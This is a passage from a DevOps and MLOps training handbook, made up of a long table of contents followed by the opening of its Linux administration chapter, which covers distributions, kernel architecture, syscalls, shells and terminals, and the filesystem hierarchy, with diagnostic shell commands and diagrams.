- [Phase 08 (Part 3) — Industry Project 08: Enterprise Jenkins Pipeline for Spring Boot Microservices](#phase-08-part-3-industry-project-08-enterprise-jenkins-pipeline-for-spring-boot-microservices)
- [Phase 08 (Part 4) — Practical Exercises and Interview Preparation](#phase-08-part-4-practical-exercises-and-interview-preparation)
  - [8.6 Practical Exercises (Section H)](#86-practical-exercises-section-h)
  - [8.7 Interview Preparation (Section I)](#87-interview-preparation-section-i)
- [Phase 08 Summary, Checkpoints, and Handoff to Phase 09](#phase-08-summary-checkpoints-and-handoff-to-phase-09)
- [Phase 09 — Docker and Container Engineering](#phase-09-docker-and-container-engineering)
  - [9.1 Containers vs. VMs & Docker Architecture (Topics 1–5)](#91-containers-vs-vms-docker-architecture-topics-15)
  - [9.2 Dockerfiles, Layers, Multi-Stage Builds & BuildKit (Topics 6–8, 14–15)](#92-dockerfiles-layers-multi-stage-builds-buildkit-topics-68-1415)
  - [9.3 Volumes, Networking, Compose & Registries (Topics 9–13)](#93-volumes-networking-compose-registries-topics-913)
- [Phase 09 (Part 2) — Health Checks, Resources, Security, Scanning & Troubleshooting](#phase-09-part-2-health-checks-resources-security-scanning-troubleshooting)
  - [9.4 Health Checks, Resources, Security & Scanning (Topics 16–19)](#94-health-checks-resources-security-scanning-topics-1619)
  - [9.5 Troubleshooting Exit Codes & Diagnostics (Topic 20)](#95-troubleshooting-exit-codes-diagnostics-topic-20)
- [Phase 09 (Part 3) — Industry Project 09: Containerized Full Stack (`projects/phase-09-docker-stack/`)](#phase-09-part-3-industry-project-09-containerized-full-stack-projectsphase-09-docker-stack)
- [Phase 09 (Part 4) — Exercises and Interview Preparation](#phase-09-part-4-exercises-and-interview-preparation)
  - [9.6 Practical Exercises (Section H)](#96-practical-exercises-section-h)
  - [9.7 Interview Preparation (Section I)](#97-interview-preparation-section-i)
- [Phase 09 Summary, Checkpoints, and Handoff to Phase 10](#phase-09-summary-checkpoints-and-handoff-to-phase-10)
- [Phase 10 — Terraform and Infrastructure as Code](#phase-10-terraform-and-infrastructure-as-code)
  - [10.1 IaC Fundamentals & Terraform Architecture (Topics 1–10)](#101-iac-fundamentals-terraform-architecture-topics-110)
  - [10.2 Modules, State, Locking, Workspaces, Lifecycle & Imports (Topics 11–17)](#102-modules-state-locking-workspaces-lifecycle-imports-topics-1117)
- [Phase 10 (Part 2) — Testing, Security, Policy Checks & CI/CD Integration](#phase-10-part-2-testing-security-policy-checks-cicd-integration)
  - [10.3 `terraform test` (`.tftest.hcl`), Security & CI/CD (Topics 18–20)](#103-terraform-test-tftesthcl-security-cicd-topics-1820)
- [Phase 10 (Part 3) — Industry Project 10: Reusable AWS Terraform Modules](#phase-10-part-3-industry-project-10-reusable-aws-terraform-modules)
- [Phase 10 (Part 4) — Exercises and Interview Preparation](#phase-10-part-4-exercises-and-interview-preparation)
  - [10.4 Practical Exercises (Section H)](#104-practical-exercises-section-h)
  - [10.5 Interview Preparation (Section I)](#105-interview-preparation-section-i)
- [Phase 10 Summary, Checkpoints, and Handoff to Phase 11](#phase-10-summary-checkpoints-and-handoff-to-phase-11)
- [Phase 11 — AWS Cloud Engineering](#phase-11-aws-cloud-engineering)
  - [11.1 Cloud Fundamentals, Global Infra & IAM (Topics 1–3)](#111-cloud-fundamentals-global-infra-iam-topics-13)
  - [11.2 Compute & Storage: EC2, AMIs, EBS & S3 (Topics 4–7)](#112-compute-storage-ec2-amis-ebs-s3-topics-47)
- [Phase 11 (Part 2) — VPC, Load Balancing, RDS, Containers, Serverless, Security & FinOps](#phase-11-part-2-vpc-load-balancing-rds-containers-serverless-security-finops)
  - [11.3 VPC Networking, ALB/NLB, ASG & Route 53 (Topics 8–17, 19)](#113-vpc-networking-albnlb-asg-route-53-topics-817-19)
  - [11.4 RDS, CloudWatch, ECR, ECS, EKS, Lambda, KMS & Secrets Manager (Topics 18, 20–26)](#114-rds-cloudwatch-ecr-ecs-eks-lambda-kms-secrets-manager-topics-18-2026)
  - [11.5 High Availability & AWS Cost Optimization (Topics 27–28)](#115-high-availability-aws-cost-optimization-topics-2728)
- [Phase 11 (Part 3) — Industry Project 11: Highly Available Full-Stack App on AWS](#phase-11-part-3-industry-project-11-highly-available-full-stack-app-on-aws)
- [Phase 11 (Part 4) — Exercises and Interview Preparation](#phase-11-part-4-exercises-and-interview-preparation)
  - [11.6 Practical Exercises (Section H)](#116-practical-exercises-section-h)
  - [11.7 Interview Preparation (Section I)](#117-interview-preparation-section-i)
- [Phase 11 Summary, Checkpoints, and Handoff to Phase 12](#phase-11-summary-checkpoints-and-handoff-to-phase-12)
- [Phase 12 — Kubernetes and Advanced Container Orchestration](#phase-12-kubernetes-and-advanced-container-orchestration)
  - [12.1 Architecture: Control Plane & Worker Nodes (Topics 1–9)](#121-architecture-control-plane-worker-nodes-topics-19)
  - [12.2 Workloads, Config, Storage & Networking (Topics 10–24)](#122-workloads-config-storage-networking-topics-1024)
- [Phase 12 (Part 2) — Scaling, Helm 4, Security, Delivery Strategies, EKS & Troubleshooting](#phase-12-part-2-scaling-helm-4-security-delivery-strategies-eks-troubleshooting)
  - [12.3 Autoscaling, Scheduling & Availability (Topics 25–26, 30–31)](#123-autoscaling-scheduling-availability-topics-2526-3031)
  - [12.4 Helm 4, RBAC, NetworkPolicies & Pod Security (Topics 27–29, 35–36)](#124-helm-4-rbac-networkpolicies-pod-security-topics-2729-3536)
  - [12.5 Rollout Strategies & Troubleshooting (Topics 32–34, 36)](#125-rollout-strategies-troubleshooting-topics-3234-36)
- [Phase 12 (Part 3) — Industry Project 12: Spring Boot Microservices on Amazon EKS (`projects/phase-12-kubernetes-eks/`)](#phase-12-part-3-industry-project-12-spring-boot-microservices-on-amazon-eks-projectsphase-12-kubernetes-eks)
- [Phase 12 (Part 4) — Exercises and Interview Preparation](#phase-12-part-4-exercises-and-interview-preparation)
  - [12.6 Practical Exercises (Section H)](#126-practical-exercises-section-h)
  - [12.7 Interview Preparation (Section I)](#127-interview-preparation-section-i)
- [Phase 12 Summary, Checkpoints, and Handoff to Phase 13](#phase-12-summary-checkpoints-and-handoff-to-phase-13)
- [Phase 13 — GitOps and Modern Deployment Engineering](#phase-13-gitops-and-modern-deployment-engineering)
  - [13.1 OpenGitOps Principles & Argo CD Architecture (Topics 1–4)](#131-opengitops-principles-argo-cd-architecture-topics-14)
  - [13.2 Repo Structure, Sync, Helm/Kustomize, Security & Progressive Delivery (Topics 5–17)](#132-repo-structure-sync-helmkustomize-security-progressive-delivery-topics-517)
- [Phase 13 (Part 2) — Industry Project 13: GitHub + Argo CD + Rollouts (`projects/phase-13-gitops-argocd/`)](#phase-13-part-2-industry-project-13-github-argo-cd-rollouts-projectsphase-13-gitops-argocd)
- [Phase 13 (Part 3) — Exercises and Interview Preparation](#phase-13-part-3-exercises-and-interview-preparation)
  - [13.3 Exercises (Section H)](#133-exercises-section-h)
  - [13.4 Interview Preparation (Section I)](#134-interview-preparation-section-i)
- [Phase 13 Summary & Handoff to Stage 4 (Phase 14)](#phase-13-summary-handoff-to-stage-4-phase-14)
- [Phase 14 — Monitoring, Logging and Observability](#phase-14-monitoring-logging-and-observability)
  - [14.1 Three Pillars + OpenTelemetry Architecture (Topics 1–4, 13–15)](#141-three-pillars-opentelemetry-architecture-topics-14-1315)
  - [14.2 PromQL, Golden Signals, JVM & Infra Metrics, ELK vs. Loki (Topics 5–12, 16–20)](#142-promql-golden-signals-jvm-infra-metrics-elk-vs-loki-topics-512-1620)
  - [14.3 SLIs, SLOs, SLAs & Multi-Window Burn-Rate Alerts (Topics 21–24)](#143-slis-slos-slas-multi-window-burn-rate-alerts-topics-2124)
- [Phase 14 (Part 2) — Industry Project 14: Enterprise Observability Stack (`projects/phase-14-observability/`)](#phase-14-part-2-industry-project-14-enterprise-observability-stack-projectsphase-14-observability)
- [Phase 14 (Part 3) — Exercises and Interview Preparation](#phase-14-part-3-exercises-and-interview-preparation)
  - [14.4 Exercises (Section H)](#144-exercises-section-h)
  - [14.5 Interview Preparation (Section I)](#145-interview-preparation-section-i)
- [Phase 14 Summary & Handoff to Phase 15](#phase-14-summary-handoff-to-phase-15)
- [Phase 15 — DevSecOps and Software Supply Chain Security](#phase-15-devsecops-and-software-supply-chain-security)
  - [15.1 Secure SDLC & Automated Security Gates (Topics 1–12)](#151-secure-sdlc-automated-security-gates-topics-112)
  - [15.2 Secrets, SBOM, Signing, Supply Chain & Policy as Code (Topics 13–22)](#152-secrets-sbom-signing-supply-chain-policy-as-code-topics-1322)
- [Phase 15 (Part 2) — Industry Project 15, Exercises & Interview Prep](#phase-15-part-2-industry-project-15-exercises-interview-prep)
  - [15.3 Enterprise DevSecOps Pipeline (`projects/phase-15-devsecops/`)](#153-enterprise-devsecops-pipeline-projectsphase-15-devsecops)
  - [15.4 Exercises & Interview Prep (Sections H & I)](#154-exercises-interview-prep-sections-h-i)
- [Phase 15 Summary & Handoff to Stage 5 (Phase 16: MLOps!)](#phase-15-summary-handoff-to-stage-5-phase-16-mlops)
- [Phase 16 — MLOps Fundamentals and Machine Learning Infrastructure](#phase-16-mlops-fundamentals-and-machine-learning-infrastructure)
  - [16.1 MLOps Lifecycle: Why ML Differs from Traditional Software (Topics 1–10)](#161-mlops-lifecycle-why-ml-differs-from-traditional-software-topics-110)
  - [16.2 Training, Tuning, Evaluation, Airflow 3 & Kubeflow (Topics 11–20)](#162-training-tuning-evaluation-airflow-3-kubeflow-topics-1120)
- [Phase 16 (Part 2) — Project 16, Exercises & Interview Prep](#phase-16-part-2-project-16-exercises-interview-prep)
  - [16.3 Project 16: Automated Training & Registry Pipeline (`projects/phase-16-mlops-training/`)](#163-project-16-automated-training-registry-pipeline-projectsphase-16-mlops-training)
  - [16.4 Exercises & Interview Prep (Sections H & I)](#164-exercises-interview-prep-sections-h-i)
- [Phase 16 Summary & Handoff to Phase 17](#phase-16-summary-handoff-to-phase-17)
- [Phase 17 — ML Model Serving, Inference and Monitoring](#phase-17-ml-model-serving-inference-and-monitoring)
  - [17.1 Serialization, Serving Patterns & GPU Inference (Topics 1–10)](#171-serialization-serving-patterns-gpu-inference-topics-110)
  - [17.2 Drift Detection, Evidently AI, Prometheus & Retraining Triggers (Topics 11–20)](#172-drift-detection-evidently-ai-prometheus-retraining-triggers-topics-1120)
- [Phase 17 (Part 2) — Project 17, Exercises & Interview Prep](#phase-17-part-2-project-17-exercises-interview-prep)
  - [17.3 Project 17: ML Inference & Drift Platform (`projects/phase-17-ml-serving/`)](#173-project-17-ml-inference-drift-platform-projectsphase-17-ml-serving)
  - [17.4 Exercises & Interview Prep (Sections H & I)](#174-exercises-interview-prep-sections-h-i)
- [Phase 17 Summary & Handoff to Phase 18 (LLMOps!)](#phase-17-summary-handoff-to-phase-18-llmops)
- [Phase 18 — LLMOps and Generative AI Infrastructure](#phase-18-llmops-and-generative-ai-infrastructure)
  - [18.1 Hosted vs. Self-Hosted & Serving Engines (Topics 1–7)](#181-hosted-vs-self-hosted-serving-engines-topics-17)
  - [18.2 GPU VRAM Math, Quantization, Continuous Batching & KV Cache (Topics 8–16)](#182-gpu-vram-math-quantization-continuous-batching-kv-cache-topics-816)
  - [18.3 Routing, Rate Limiting, Monitoring & Cost Optimization (Topics 17–22)](#183-routing-rate-limiting-monitoring-cost-optimization-topics-1722)
- [Phase 18 (Part 2) — Project 18, Exercises & Interview Prep](#phase-18-part-2-project-18-exercises-interview-prep)
  - [18.4 Project 18: Scalable LLM Gateway & Cost Tracker (`projects/phase-18-llmops-gateway/`)](#184-project-18-scalable-llm-gateway-cost-tracker-projectsphase-18-llmops-gateway)
  - [18.5 Exercises & Interview Prep (Sections H & I)](#185-exercises-interview-prep-sections-h-i)
- [Phase 18 Summary & Handoff to Phase 19 (RAG & AgentOps!)](#phase-18-summary-handoff-to-phase-19-rag-agentops)
- [Phase 19 — RAG Systems, AI Agents and AgentOps](#phase-19-rag-systems-ai-agents-and-agentops)
  - [19.1 Production RAG Engineering (Topics 1–13)](#191-production-rag-engineering-topics-113)
  - [19.2 AI Agent Engineering & Production AgentOps (Topics 14–30)](#192-ai-agent-engineering-production-agentops-topics-1430)
- [Phase 19 (Part 2) — Project 19, Exercises & Interview Prep](#phase-19-part-2-project-19-exercises-interview-prep)
  - [19.3 Project 19: Guarded Multi-Agent Hybrid RAG Platform (`projects/phase-19-rag-agents/`)](#193-project-19-guarded-multi-agent-hybrid-rag-platform-projectsphase-19-rag-agents)
  - [19.4 Exercises & Interview Prep (Sections H & I)](#194-exercises-interview-prep-sections-h-i)
- [Phase 19 Summary & Handoff to Final Capstone (Phase 20!)](#phase-19-summary-handoff-to-final-capstone-phase-20)
- [Phase 20 — Enterprise Production Engineering and Final Capstone](#phase-20-enterprise-production-engineering-and-final-capstone)
  - [20.1 Unifying All 7 Layers: The NexusFlow Enterprise AI Platform](#201-unifying-all-7-layers-the-nexusflow-enterprise-ai-platform)
    - [Component Responsibilities & Communication Contracts](#component-responsibilities-communication-contracts)
  - [20.2 End-to-End Request, RAG, ML, and Agent Sequence Flow](#202-end-to-end-request-rag-ml-and-agent-sequence-flow)
  - [20.3 Zero-Trust Software & AI Supply-Chain Delivery Loop](#203-zero-trust-software-ai-supply-chain-delivery-loop)
  - [20.4 Multi-AZ High Availability & Cross-Region DR Topology](#204-multi-az-high-availability-cross-region-dr-topology)
  - [20.5 Master Traceability Matrix Across All 20 Phases](#205-master-traceability-matrix-across-all-20-phases)
- [Phase 20 (Part 2) — HA, Autoscaling, DR, Incident Ops, SLOs & FinOps](#phase-20-part-2-ha-autoscaling-dr-incident-ops-slos-finops)
  - [20.6 Reliability Engineering & Autoscaling Strategy](#206-reliability-engineering-autoscaling-strategy)
  - [20.7 Disaster Recovery (DR), Backups & Game Days](#207-disaster-recovery-dr-backups-game-days)
  - [20.8 SLO Implementation & Multi-Window Burn-Rate Alerting](#208-slo-implementation-multi-window-burn-rate-alerting)
  - [20.9 Incident Management (SEV-1 to SEV-4) & Postmortems](#209-incident-management-sev-1-to-sev-4-postmortems)
  - [20.10 Enterprise FinOps & AI Cost Optimization](#2010-enterprise-finops-ai-cost-optimization)
    - [Reference Monthly Baseline Budget (Illustrative Mid-Scale Production)](#reference-monthly-baseline-budget-illustrative-mid-scale-production)
- [Phase 20 (Part 3) — Capstone Project 20, Exercises & Principal Interviews](#phase-20-part-3-capstone-project-20-exercises-principal-interviews)
  - [20.11 Project 20: NexusFlow Enterprise AI Platform Capstone](#2011-project-20-nexusflow-enterprise-ai-platform-capstone)
    - [1–5. Business Scenario, Problem, Objectives, Functional & Non-Functional Requirements](#15-business-scenario-problem-objectives-functional-non-functional-requirements)
    - [6–10. Technology Selection, Architecture & Complete Folder Structure](#610-technology-selection-architecture-complete-folder-structure)
    - [11–16. Installation, Execution, Testing & Validation](#1116-installation-execution-testing-validation)
    - [17–22. Failure Simulation, Troubleshooting, Security, Performance & Cost Notes](#1722-failure-simulation-troubleshooting-security-performance-cost-notes)
    - [23. Final Deliverables Checklist](#23-final-deliverables-checklist)
  - [20.12 Capstone Hands-On Exercises](#2012-capstone-hands-on-exercises)
  - [20.13 Principal-Level System Design & Interview Q&A](#2013-principal-level-system-design-interview-qa)
- [Phase 20 (Part 4) — Final Summary, Mastery Checklist & Release Sign-Off](#phase-20-part-4-final-summary-mastery-checklist-release-sign-off)
  - [Final 20-Phase Completion Summary](#final-20-phase-completion-summary)
  - [Role-Based Mastery Takeaways](#role-based-mastery-takeaways)
  - [Production Go-Live Readiness Gate (20-Point Sign-Off)](#production-go-live-readiness-gate-20-point-sign-off)
  - [Honest Scope & Local Verification Disclaimer](#honest-scope-local-verification-disclaimer)
- [Appendix A — Glossary of Terms](#appendix-a-glossary-of-terms)
- [Appendix B — Official Documentation and References](#appendix-b-official-documentation-and-references)
  - [Phase 01 — Linux Administration & OS Fundamentals](#phase-01-linux-administration-os-fundamentals)
  - [Phase 02 — Computer Networking & Reverse Proxies](#phase-02-computer-networking-reverse-proxies)
  - [Phase 03 — Git, GitHub & Professional Workflows](#phase-03-git-github-professional-workflows)
  - [Phase 04 — Bash, Python & Infrastructure Automation](#phase-04-bash-python-infrastructure-automation)
  - [Phase 05 — Ansible & Configuration Management](#phase-05-ansible-configuration-management)
  - [Phase 06 — Build Automation & Application Testing](#phase-06-build-automation-application-testing)
  - [Phase 07 — GitHub Actions CI/CD Engineering](#phase-07-github-actions-cicd-engineering)
  - [Phase 08 — Jenkins Enterprise CI/CD](#phase-08-jenkins-enterprise-cicd)
  - [Phase 09 — Docker & Container Engineering](#phase-09-docker-container-engineering)
  - [Phase 10 — Terraform & Infrastructure as Code](#phase-10-terraform-infrastructure-as-code)
  - [Phase 11 — AWS Cloud Engineering](#phase-11-aws-cloud-engineering-1)
  - [Phase 12 — Kubernetes & Amazon EKS](#phase-12-kubernetes-amazon-eks)
  - [Phase 13 — GitOps & Argo CD](#phase-13-gitops-argo-cd)
  - [Phase 14 — Observability & SRE](#phase-14-observability-sre)
  - [Phase 15 — DevSecOps & Supply Chain Security](#phase-15-devsecops-supply-chain-security)
  - [Phase 16 — MLOps Training & Infrastructure](#phase-16-mlops-training-infrastructure)
  - [Phase 17 — ML Model Serving & Drift Monitoring](#phase-17-ml-model-serving-drift-monitoring)
  - [Phase 18 — LLMOps & Generative AI Infrastructure](#phase-18-llmops-generative-ai-infrastructure)
  - [Phase 19 — RAG Systems, AI Agents & AgentOps](#phase-19-rag-systems-ai-agents-agentops)
  - [Phase 20 — Enterprise Production Engineering & Final Capstone](#phase-20-enterprise-production-engineering-final-capstone)


---

<!-- SOURCE: chapters/phase_01_linux/01_part1_architecture_os_fs.md -->

# Phase 01 — Linux Administration and Operating System Fundamentals

> **Verified Phase 01 Baseline (December 2026):**  
> **Primary Lab OS:** Ubuntu 26.04 LTS (*Resolute Raccoon* — Kernel 7.0 GA, `systemd` v259, OpenSSH 10.2p1, GNU Bash 5.3.9, Chrony 4.8)  
> **Enterprise Cross-Checks:** Ubuntu 24.04 LTS (*Noble Numbat* — Kernel 6.8, `systemd` v255.4, OpenSSH 9.6p1, Bash 5.2.21), Debian 13.8 (*Trixie* — Kernel 6.12 LTS, `systemd` 257, OpenSSH 10.0p1), RHEL 10.3 (Kernel 6.12.0 series, OpenSSH 9.9, Image Mode `bootc`), Alpine Linux 3.25.1 (`musl`, BusyBox, OpenRC)  
> **Phase Project:** `projects/phase-01-linux-admin-toolkit/` — *NexusOps Linux Server Administration & Automation Toolkit*

---

## 1.1 Introduction to Linux and Distributions (Topics 1–2)

### A. Fundamentals

**What is Linux?**  
Strictly speaking, **Linux** is a monolithic, Unix-like operating system **kernel** first released by Linus Torvalds in 1991. What engineers call "a Linux server" is a **Linux distribution** combining the Linux kernel with a C standard library (`glibc` or `musl`), user-space utilities (GNU Coreutils or BusyBox), an init/service manager (`systemd` or OpenRC), a package manager (`apt`, `dnf`, or `apk`), and security frameworks (AppArmor or SELinux).

**Why is it needed and what problem does it solve?**  
Modern backend, cloud, and AI infrastructure requires an operating system that is:
- **Automatable and headless-first:** text configuration files, deterministic CLI interfaces, and scriptable APIs (`systemd`, `/proc`, `/sys`).
- **Predictably licensed and open-source:** inspectable source code, zero per-core OS license tax at hyperscale, and fast CVE patching across CPU architectures (`x86_64`, `arm64`/Graviton, RISC-V).
- **Container- and GPU-native:** Linux primitives (**namespaces**, **cgroups v2**, **OverlayFS**, **eBPF**) *are* the runtime foundation of Docker, Kubernetes, and modern NVIDIA CUDA/ROCm AI compute nodes.

**When to use vs. when not to use Linux:**
- **Use Linux** for web/API servers (Spring Boot, FastAPI, Node.js, Go), databases, message brokers, Kubernetes nodes, CI/CD runners, and ML/LLM training and inference servers.
- **Avoid raw Linux VM administration** when a managed platform eliminates undifferentiated heavy lifting (for example, AWS RDS instead of self-managed PostgreSQL patches on a small team), or when workloads specifically require Windows kernel APIs (.NET Framework legacy apps, Active Directory Domain Controllers, Windows desktop automation).

### B. Distribution Families Compared

Understanding **lineage** prevents wasted debugging hours—commands, paths, and security modules differ sharply across families:

| Family / Distro | Verified Release | C Library / Init | Package Mgr | Default LSM | Typical Production Role |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **Ubuntu LTS** (Debian lineage) | **26.04 LTS** / **24.04 LTS** | `glibc` / `systemd` (259 / 255.4) | `apt` / `dpkg` | AppArmor | Cloud VMs, EKS/GKE worker nodes, GPU/CUDA AI hosts, developer workstations |
| **Debian** (Upstream) | **13.8** (*Trixie*) | `glibc` / `systemd` (257) | `apt` / `dpkg` | AppArmor | Minimal stable servers, upstream base for slim Docker images |
| **RHEL / Rocky / Alma** (RPM lineage) | **RHEL 10.3** / **9.9** | `glibc` / `systemd` | `dnf` / `rpm` | SELinux (Enforcing) | Banks, government, regulated enterprises, FIPS compliance, Image Mode (`bootc`) |
| **Amazon Linux 2023** (RPM lineage) | AL2023 | `glibc` / `systemd` | `dnf` / `rpm` | SELinux (Permissive/custom) | AWS-tuned EC2/ECS/EKS compute nodes with deterministic package-repo locking |
| **Alpine Linux** (Independent) | **3.25.1** | `musl` / OpenRC | `apk` | Minimal (seccomp/grsec optional) | Ultra-small container images (~5–8 MB), sidecars, edge proxies |

> **Legacy vs. Modern Shift — `glibc` vs. `musl` Pitfall for Java & AI Engineers:**  
> Alpine uses `musl libc` instead of GNU `glibc`. Many Python ML wheels (`torch`, `numpy`, `scipy`, CUDA bindings) ship `manylinux` binaries compiled against `glibc`; installing them on Alpine triggers slow source compilation or silent runtime crashes. DNS resolution edge cases also differ under `musl`. Use **Debian-slim** or **Ubuntu/Distroless** for Python/AI and JVM workloads unless you explicitly validate `musl` builds.

> **Modern Shift — RHEL 10 Image Mode (`bootc`):**  
> Traditional servers mutate in place via `apt`/`dnf`. RHEL 10 introduced container-native **Image Mode** (`bootc`), letting teams build, scan, sign, and roll back the entire OS image through container registries and GitOps workflows—bridging Linux administration (Phase 01) directly with immutable container platforms (Phases 09, 13, and 15).

### C. Checking OS & Kernel Identity

```bash
# Always inspect the exact OS release, kernel, architecture, and init system first
cat /etc/os-release
uname -srmo
ps -p 1 -o comm=
dpkg --print-architecture 2>/dev/null || rpm --eval '%{_arch}' 2>/dev/null || uname -m
```

- `/etc/os-release` is the standardized, distro-agnostic source of truth (prefer it over legacy `lsb_release` or `/etc/redhat-release`).
- `ps -p 1 -o comm=` confirms whether PID 1 is `systemd` (or `init`/OpenRC/container entrypoint like `java`/`tini`).

---

## 1.2 Linux Architecture: Kernel Space, User Space, and System Calls (Topics 3–4)

### A. Fundamentals

CPU architectures enforce **hardware privilege rings** (`Ring 0` supervisor/kernel mode vs. `Ring 3` unprivileged user mode on `x86_64`, or `EL1`/`EL0` on `arm64`). This isolation stops a buggy Spring Boot service or crashing Python script from corrupting another process's memory or writing raw blocks to disk.

- **User space (`Ring 3`):** Shells, JVM, Python interpreter, Nginx, `systemd` daemons, `glibc`. Cannot directly touch hardware or kernel memory.
- **System Call Interface (SCI):** Controlled gate (e.g., `syscall` instruction on `x86_64`) enabling user space to request kernel services (`openat`, `read`, `write`, `clone`, `mmap`, `futex`, `socket`, `epoll_wait`).
- **Kernel space (`Ring 0`):** Process scheduler (**EEVDF** / `sched_ext`), virtual memory manager, Virtual File System (**VFS**), network stack (TCP/IP, Netfilter/`nftables`), device drivers (NVMe, NIC, GPU), **cgroups v2**, **namespaces**, and **LSM** hooks (AppArmor/SELinux).

### B. Architecture Diagram

```mermaid
flowchart TB
    subgraph US["User Space (Ring 3 / EL0 — Unprivileged)"]
        APP["Applications: Java 25 JVM / Python FastAPI / Nginx / Bash"]
        LIB["Standard Libraries: glibc or musl / OpenSSL / CUDA Runtime"]
        SYS["System Daemons: systemd (PID 1) / sshd / journald / chronyd"]
        APP --> LIB
        SYS --> LIB
    end

    SCI["System Call Interface (SCI) — syscall / sysenter trap + LSM Security Checks"]
    LIB --> SCI
    APP -. "Direct syscall (rare, e.g. Go runtime)" .-> SCI

    subgraph KS["Kernel Space (Ring 0 / EL1 — Privileged)"]
        SCHED["CPU Scheduler (EEVDF + sched_ext BPF)"]
        MM["Memory Mgmt (Virtual Memory / Page Cache / OOM)"]
        VFS["VFS Layer (ext4 / XFS / OverlayFS / procfs / sysfs)"]
        NET["Network Stack (Sockets / TCP-IP / nftables / eBPF)"]
        ISO["Container Primitives (Namespaces / cgroups v2)"]
        DRV["Device Drivers (NVMe / VirtIO / NIC / GPU)"]
        VFS --> DRV
        NET --> DRV
    end

    SCI --> SCHED
    SCI --> MM
    SCI --> VFS
    SCI --> NET
    SCI --> ISO

    subgraph HW["Hardware / Hypervisor"]
        CPU["CPU / Cores / NUMA"]
        RAM["DRAM / HBM"]
        DISK["NVMe / SSD / EBS"]
        NIC["NIC / SmartNIC"]
        GPU["GPU / TPU (AI Nodes)"]
    end

    SCHED --> CPU
    MM --> RAM
    DRV --> DISK
    DRV --> NIC
    DRV --> GPU
```

#### Syscall Execution Flow (Example: Spring Boot reading `application.yml`)

```mermaid
sequenceDiagram
    participant App as "Spring Boot (JVM)"
    participant Lib as "glibc"
    participant K as "Linux Kernel (VFS + LSM)"
    participant PC as "Page Cache / NVMe"

    App->>Lib: FileInputStream open & read
    Lib->>K: openat(AT_FDCWD, "/opt/nexus/config/application.yml", O_RDONLY)
    K->>K: Resolve dentry & inode, check DAC (rwx) + LSM (AppArmor/SELinux)
    K-->>Lib: Return file descriptor (fd=42)
    Lib->>K: read(42, buf, 4096)
    alt Page Cache Hit
        K->>PC: Copy bytes from RAM Page Cache to user buffer
    else Page Cache Miss
        K->>PC: Issue NVMe block read (process sleeps in state D)
        PC-->>K: DMA transfer complete + IRQ wakes process
    end
    K-->>Lib: Return byte count read
    Lib-->>App: Buffer populated (JVM continues in Ring 3)
```

> **Performance Insight:** Context-switching from Ring 3 to Ring 0 and back is cheap individually (tens to hundreds of nanoseconds) but costly at millions of syscalls per second. That is why high-throughput systems (Nginx, Kafka, Netty, Redis) minimize syscalls via `epoll`, `sendfile` (zero-copy), memory-mapped I/O (`mmap`), or **`io_uring`**.

### C. Observing Kernel Interactions

```bash
# Inspect live kernel ring buffer (hardware, drivers, OOM kills, AppArmor denials)
sudo dmesg -T --level=err,warn | tail -n 30

# Trace syscalls made by a command (great for debugging "file not found" or slow startup)
strace -f -e trace=openat,stat,connect ls /etc/hosts 2>&1 | head -n 25

# Check loaded kernel modules (e.g., overlay, br_netfilter, nvidia)
lsmod | head -n 20

# View kernel boot parameters
cat /proc/cmdline
```

---

## 1.3 Shell, Terminal, TTY, and PTY (Topic 5)

### A. Fundamentals

Beginners conflate **terminal**, **TTY/PTY**, and **shell**—separating them makes SSH bugs, Docker `-it` flags, and hang-ups crystal clear:

| Component | Role | Examples |
| :--- | :--- | :--- |
| **Terminal Emulator** | GUI/client program rendering characters, colors, and sending keystrokes | Windows Terminal, iTerm2, Alacritty, Kitty, VS Code terminal |
| **TTY / PTY** | Kernel teletype / pseudo-terminal device pair mediating line editing, echo, signals (`Ctrl+C` → `SIGINT`) | `/dev/tty1` (console), `/dev/pts/0` (SSH/terminal tab) |
| **Shell** | User-space command interpreter parsing syntax, expanding variables, spawning pipelines, running scripts | GNU **Bash** (5.3/5.2), `zsh`, `dash` (`/bin/sh` on Ubuntu/Debian), `ash` (Alpine) |

> **Why `/bin/sh` != `/bin/bash` Matters in CI/CD & Docker:**  
> On Ubuntu and Debian, `/bin/sh` is a symlink to **`dash`** (fast POSIX shell *without* arrays, `[[ ]]`, `pipefail`, or brace expansion). Scripts using Bash features with `#!/bin/sh` work on RHEL (where `/bin/sh` points to `bash`) and **break mysteriously on Ubuntu, Debian, and Alpine (`ash`)**. Always use `#!/usr/bin/env bash` for Bash scripts.

### B. Checking Shell Type and Standard Streams

Every Linux process inherits three standard file descriptors:
- `fd 0` — **`stdin`** (standard input)
- `fd 1` — **`stdout`** (standard output)
- `fd 2` — **`stderr`** (standard error)

```bash
# Confirm your active shell, PTY, and /bin/sh target
echo "Shell: $SHELL | Running: $BASH_VERSION"
tty
ls -l /bin/sh
```

---

## 1.4 The Linux Filesystem Hierarchy (FHS 3.0 + Modern `/usr` Merge) (Topic 6)

### A. Fundamentals

Unlike Windows drive letters (`C:\`, `D:\`), Linux mounts every storage device, network share, and virtual kernel interface into **one unified inverted tree** rooted at `/`.

```mermaid
flowchart TD
    ROOT["/ (Root Filesystem)"]
    ROOT --> BIN["/bin -> /usr/bin (Merged)"]
    ROOT --> SBIN["/sbin -> /usr/sbin (Merged)"]
    ROOT --> LIB["/lib -> /usr/lib (Merged)"]
    ROOT --> ETC["/etc (Host Config Files)"]
    ROOT --> USR["/usr (Read-only Vendor Binaries & Libs)"]
    ROOT --> VAR["/var (Mutable Data: logs, spool, container layers)"]
    ROOT --> OPT["/opt (Self-contained Apps: NexusFlow, JDK, agents)"]
    ROOT --> HOME["/home (User Dirs) & /root (Root Home)"]
    ROOT --> TMP["/tmp (World-writable Temp — often tmpfs)"]
    ROOT --> RUN["/run (Runtime Ephemeral State — tmpfs)"]
    ROOT --> SRV["/srv (Site Service Data)"]
    ROOT --> BOOT["/boot (Kernel, initrd, GRUB/EFI)"]
    ROOT --> VIRT["Virtual FS: /proc, /sys, /dev"]

    VAR --> VLOG["/var/log (Logs & journald)"]
    VAR --> VLIB["/var/lib (PostgreSQL, Docker, kubelet, apt)"]
    VAR --> VCACHE["/var/cache (Package caches)"]
```

| Path | Purpose | Persistence | Operational / Security Note |
| :--- | :--- | :--- | :--- |
| `/etc` | System & daemon configuration text files | Persistent | Back up; manage with Ansible (Phase 05); never store large binaries here |
| `/usr` | Vendor-installed binaries, libraries, docs | Persistent | **Modern `/usr`-merge:** `/bin`, `/sbin`, `/lib`, `/lib64` are symlinks into `/usr/*` on Ubuntu 24.04/26.04, Debian 13, and RHEL 10 |
